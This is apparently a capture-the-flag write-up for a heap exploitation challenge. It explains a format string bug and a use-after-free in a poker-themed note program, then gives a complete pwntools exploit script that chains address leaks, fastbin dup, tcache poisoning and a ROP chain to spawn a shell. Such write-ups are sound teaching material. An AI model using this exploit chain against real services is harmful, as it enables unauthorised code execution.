# All in

Tags : FastBin Dup, Chunk Overlap, Tcache Poisoning, Format String, ROP

## Recon

Given a binary name **All in, libc.so** and a linker.

<figure><img src="../../.gitbook/assets/image (1).png" alt=""><figcaption></figcaption></figure>

The protection is full here. From RELRO until PIE so we have limited way to spawning a shell here. Let's investigate the binary direclty. Here below the reconstucted code by our fellow LLM.

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdbool.h>

#define MAX_SEATS 10
#define MIN_BET 10
#define MAX_NOTE_SIZE 0x78  

char *notes[MAX_SEATS] = {0};
void setup(void);
void show_menu(void);
void cmd_add(void);
void cmd_view(void);
void cmd_delete(void); 

int main(void)
{
    int choice = -1;
    setup();

    puts("Welcome to the King's Hold'em Lounge.");
    puts("Wait are you guys all friends?");
    puts("Whatever we get comission anyways let's start.");

    while (choice != 4) {
        show_menu();
        if (scanf("%d%*c", &choice) != 1) {
            puts("Invalid input.");
            int c;
            while ((c = getchar()) != '\n' && c != EOF) {}
            choice = -1;
            continue;
        }

        switch (choice) {
            case 1:
                cmd_add();
                break;
            case 2:
                cmd_view();
                break;
            case 3:
                cmd_delete();
                break;
            case 4:
                puts("See you next time.");
                break;
            default:
                puts("We don't do that here.");
                break;
        }
    }
    return 0;
}

void show_menu(void)
{
    puts("=== King's Hold'em Lounge ===");
    puts("[1] Raise");
    puts("[2] Peek");
    puts("[3] Fold");
    puts("[4] Bail out");
    printf(">> ");
}

void cmd_delete(void)
{
    int seat = 0;
    puts("Seat number: ");
    if (scanf("%d%*c", &seat) != 1) {
        puts("Invalid input.");
        return;
    }

    seat -= 1; 
    if ((unsigned)seat < MAX_SEATS) {
        if (notes[seat]) {
            free(notes[seat]);
        }
        printf("Player %d folded.\n", seat + 1);
    } else {
        puts("No such seat.");
    }
}

void cmd_view(void)
{
    int seat = 0;
    puts("Seat number: ");
    if (scanf("%d%*c", &seat) != 1) {
        puts("Invalid input.");
        return;
    }

    seat -= 1;
    if ((unsigned)seat < MAX_SEATS) {
        printf("Player %d took a look at their note:\n", seat + 1);
        if (notes[seat]) {
            printf(notes[seat], seat + 1, (long long)8 * seat, 0LL);
        } else {
            puts("There's nothing there");
        }
    } else {
        puts("No such seat.");
    }
}

void cmd_add(void)
{
    int seat = 0;
    size_t amount = 0;
    char smallbuf[120]; 
    void *heapbuf = NULL;

    printf("Seat number: ");
    if (scanf("%d%*c", &seat) != 1) {
        puts("Invalid input.");
        return;
    }

    seat -= 1;
    if ((unsigned)seat >= MAX_SEATS) {
        puts("No such seat.");
        return;
    }

    printf("Raise amount: ");
    if (scanf("%zu%*c", &amount) != 1) {
        puts("Invalid input.");
        return;
    }

    if (amount <= (size_t)MIN_BET) {
        puts("This isn't a home game, minimum $10.");
        return;
    }

    if (amount > MAX_NOTE_SIZE) {
        puts("Relax, that's too much.");
        return;
    }

    printf("Add a note for this bet: ");
    if (amount >= sizeof(smallbuf))
        amount = sizeof(smallbuf) - 1;

    if (!fgets(smallbuf, (int)amount, stdin)) {
        puts("Failed to read note.");
        return;
    }

 
    if (strchr(smallbuf, '$')) {
        puts("Sorry, we don't do tips here.");
        return;
    }

    heapbuf = malloc(amount);
    if (!heapbuf) {
        puts("Allocation failed.");
        return;
    }
    memcpy(heapbuf, smallbuf, amount);
    notes[seat] = heapbuf;

    printf("Player %d raised $%zu.\n", seat + 1, amount);
}


```

We have some vulnerablity here which

1. Format String Vulnerabilities\
   `printf(notes[seat], seat + 1, (long long)8 * seat, 0LL);` at `cmd_view` function.
2. UAF\
   Clearly at cmd\_delete is not nullify the saved pointer in the list.

So, We can exploit the format string to leak **hopefully** stack addresses, PIE Base address, Libc base address or even Heap. So let's we try to check what addresses we can got from format string vuln.

```
[+] Format String Leak: [b'0x7ffe04951310', b'\x00', b'\x00', b'$', b'\xc0', b'0xcb82ad70', b'0x1c751bd2c095d400', b'0x7ffe04955b80', b'0x5cf7cb8287f5']
```

Unfortunately, we only can got stack address and PIE leak from this but everything is useful later. So let's go to exploit steps.

## Exploit Steps

{% stepper %}
{% step %}
### Leak Heap Address

So, We can use the UAF to get heap base address. Since heap using mangle protection. We could use top chunk at the tcache list to leaking the heap base.

So we do malloc -> free -> view, and got

<figure><img src="../../.gitbook/assets/image (28).png" alt=""><figcaption></figcaption></figure>

There, we got the leak. We can unpack them to got the hex value.

<figure><img src="../../.gitbook/assets/image (29).png" alt=""><figcaption></figcaption></figure>
{% endstep %}

{% step %}
### Leak Libc Address

So, the only way we could leak the libc address is using unsorted bin but giving the constraint, we can only input maximal at 120 bytes to be allocated. So.. we need to find work around

> We will use **fastbin dup** and point it to **fake chunk** we set in one of the tcache

so the steps here is

1. We need to fill the one of tcache list ( max 7 chunks ). But when allocated first chunk we set a fake chunk metedata\
   Example :  `p64(0x0) + p64(0x78) + p64(<result mangle address 0x0>)`
2. Then, We can free 2 more so it will enter the fast bin. We will free the top chunk to trigger double free.

<figure><img src="../../.gitbook/assets/image (34).png" alt=""><figcaption></figcaption></figure>

3. Manipulate that extra chunk. \
   We need to drain the tcache again by malloc it then we could write an address which later also edit the fd pointer at the top chunk of the fast bin. We will fill the **fd** pointer with the **fake chunk** that we prepared earlier.
4. Allocate that fake chunk. \
   We intentionally put the fake chunk in the middle of another chunk so when we allocate that fake chunk, we could overwrite metadata of the next chunk.
5. Overwrite size of the chunk. S\
   ince we have control of metadata of a chunk, we will overwrite it to bigger value so it will included to unsorted bin when freed. &#x20;
6. Free the modified chunk then view.

<figure><img src="../../.gitbook/assets/image (36).png" alt="" width="203"><figcaption></figcaption></figure>

7. Unpack the result we got

<figure><img src="../../.gitbook/assets/image (37).png" alt=""><figcaption></figcaption></figure>
{% endstep %}

{% step %}
### ROP

Now we have all the needed info. Remember we have stack address that leaked, that means we could overwrite saved RIP to any address we want and of course we want trigger `system("/bin/sh")` here. **We will redo all the steps again and do fastbin dup to stack.**

1. Fill tcache list.
2. Do double free at fast bin
3. Overwrite the top chunk of fast bin to the stack address.
4. Allocate that chunk
5. Overwrite RIP to our ROP.

Our payload for this ROP must be consist of

1. `pop rdi; ret` gadget
2. address of `/bin/sh`
3. `ret` gadget
4. `system()` address
{% endstep %}

{% step %}
### Scripting

Now we have the clear steps of exploit, we can start to make the script

```python
#!/usr/bin/env python3
from pwn import *

exe = context.binary = ELF('chall_patched', checksec=False)
libc = ELF('libc.so.6', checksec=False)
def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.REMOTE:
        host = args.HOST or 'localhost'
        port = int(args.PORT or 1337)
        return remote(host, port)
    elif args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

gdbscript = '''
    continue
'''.format(**locals())

io = start()

def menu_choice(n):
    io.recvuntil(b'>> ')
    io.sendline(str(n).encode())

def add(seat, size, note):
    menu_choice(1)
    io.recvuntil(b'Seat number: ')
    io.sendline(str(seat).encode())
    io.recvuntil(b'Raise amount: ')
    io.sendline(str(size).encode())
    io.recvuntil(b'Add a note for this bet: ')
    io.sendline(note)
def view(seat):
    menu_choice(2)
    io.recvuntil(b'Seat number: ')
    io.sendline(str(seat).encode())
    io.recvuntil(b'note:\n')
    return io.recvuntil(b'\n', drop=False)

def delete(seat):
    menu_choice(3)
    io.recvuntil(b'Seat number: ')
    io.sendline(str(seat).encode())

def mangle(addr, base):
    return addr ^ (base >> 12) 

# Leaking
add(1, 0x78,b'%p %c %c %c %c %p %p %p %p')
leak = view(1).split()
success(f"Format String Leak: {leak}")
exe.address = int(leak[8], 16) - 0x17f5
stack = int(leak[0], 16)

delete(1)
leak = view(1)[:-1]
heap = struct.unpack('<Q', leak.ljust(8, b'\x00'))[0] << 12
info(f'Base address: {hex(exe.address)}\nStack address: {hex(stack)}\nHeap base: {hex(heap)}')
add(1, 0x78, b'A') # Reallocate to avoid crash

# Libc Leak using filling one tcache bin then fastbin UAF
# Fill tcache bin of size 0x80
for i in range(1, 10):
    add(i, 0x78, b'A'*8)
for i in range(15): # Protection
    add(10, 0x78, b'B'*8)
for i in range(1, 10):
    delete(i)
delete(8) # Double free
fake_chunk_metadata = p64(0) + p64(0x80) + p64(mangle(0x0, heap)) + p64(mangle(0x0, heap))
target_heap = 0x320 + (0x70 - len(fake_chunk_metadata)) 
fake_chunk = flat(
        b"A" * (0x60 - len(fake_chunk_metadata)),
        fake_chunk_metadata
)

# Drain all tcache 0f size 0x80
for i in range(5):
    add(10, 0x78, b'B'*8)
add(2, 0x78, b'C'*8) # <- Chunk to be freed into unsorted
add(1, 0x78, fake_chunk) # <- Chunk that contains fake chunk metadata 
info(f"Selected heap chunk: {hex(heap + target_heap)}\nMangled : {hex(mangle(heap + target_heap, heap))}")
add(10, 0x78, p64(mangle(heap + target_heap, heap))) # Overwrite fd pointer to point to fake chunk
unsorted = flat(
        b"B"*(32),
        0x0,
        0x501,
)

# Allocate until we get the chunk overlapping the fake chunk
add(1, 0x78, b'A') 
add(1, 0x78, b'A')

add(1, 0x78, unsorted) # Overwrite size of chunk index 2 in unsorted bin to 0x501
delete(2) # Free into unsorted bin
leak = view(2)[:-1]
libc.address = struct.unpack('<Q', leak.ljust(8, b'\x00'))[0] - 0x21ace0 
stack = stack + 0x2130
info(f'Libc Address: {hex(libc.address)}\nSystem: {hex(libc.symbols["system"])}\n Saved add rip = {hex(stack)}')

# Now overwrite the saved RIP address to trigger system('/bin/sh')
for i in range(1, 10):
    add(10, 0x78, b'B'*8)
for i in range(1, 10):
    delete(i)
delete(8) # Double free

# Drain all chunks 0f size 0x80
for i in range(7):
    add(10, 0x78, b'B'*8)
add(1, 0x78, p64(mangle(stack, heap)))

# Allocate until we get the chunk overlapping the saved RIP
add(1, 0x78, b'A')
add(1, 0x78, b'A')

payload = flat(
    b"A" * 0x8,
    0x000000000002a3e5 + libc.address,
    next(libc.search(b'/bin/sh')),
    0x0000000000029139 + libc.address,
    libc.symbols['system']
)
add(1, 0x78, payload)

io.interactive()
```
{% endstep %}
{% endstepper %}

## Shell Acquired

<figure><img src="../../.gitbook/assets/image.png" alt=""><figcaption></figcaption></figure>

<details>

<summary>Extras</summary>



</details>
